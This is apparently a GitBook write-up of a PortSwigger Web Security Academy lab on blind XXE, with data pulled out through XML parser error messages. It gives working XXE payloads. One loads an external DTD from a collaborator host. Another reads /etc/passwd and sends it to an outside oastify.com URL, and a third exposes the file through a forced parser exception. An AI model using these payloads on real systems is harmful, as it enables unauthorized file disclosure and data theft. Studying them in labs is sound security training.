---
title: "XXE Blind Data Filtering via Error Messages | PortSwigger"
description: >-
  XXE Blind Data Filtering via Error Messages notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XXE Blind Data Filtering via Error Messages

### Exploiting Blind XXE to Retrieve Data via Error Messages

{% embed URL="https://portswigger.net/web-security/XXE/blind/lab-XXE-with-data-retrieval-via-error-messages" %}

Lab: The  Check stock  feature analyzes an XML without directly displaying the answer. The objective is to use an external entity (DTD hosted on a server) to cause an error that will show the contents of the `/etc/passwd` file in the exception message. The technique of forcing the parser to include file content in a non-existent URI is used so that the exception reveals this content.

* The input point parses XML but does not return the result normally.
* The server allows the inclusion of an external DTD (hosted on the exploit domain).
* The parser error message contains sufficient information so that, if the DTD causes a poorly formed reference including the contents of a file, this content appears in the exception.

#### Load an External DTD Hosted on the Server to Operate by Adding a `DOCTYPE` Statement Pointing to the URL of the Exploit Server:

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://qf9v476vsapx2mqf01es1v7cu30xoncc.oastify.com"> %myFile;]>
<stockCheck>
<productId>
2
</productId>
<storeId>
1
</storeId>
</stockCheck>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{B6835883-87A0-49C4-82E3-FC50A3425D1A}.png" alt=""><figcaption></figcaption></figure>

The parser returns an error of type:/
`XML parser exited with error: org.XML.sax.SAXParseException; systemId: https://qf9v476...; lineNumber: 1; columnNumber: 2; The markup declarations... must be well-formed.`

2. Direct attempt to list `/etc/passwd` (problem: too many lines):

```xml
<!ENTITY % file SYSTEM "file:////etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://rrmwg8iw4b1yen2gc2qtdwjd64c00qof.oastify.com/?content=%file;'>">
%eval;
%exfil;
```

<figure><img src="../../.gitbook/assets/{5B84651A-EFC5-4877-93A0-DD0F6E71C5D3}.png" alt=""><figcaption></figcaption></figure>

3. Technique used with error context — insert the contents of the file into an impossible reference to force the parser to display in the exception:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

By triggering the reference to `file:///nonexistent/%file;`, the parser generates an exception containing the text of the included resource (`/etc/passwd`), which allows to exfil content despite the absence of a normal return to functionality.

<figure><img src="../../.gitbook/assets/{E1882B4A-229B-4C50-B42F-AD4ABC5C93B3}.png" alt=""><figcaption></figcaption></figure>
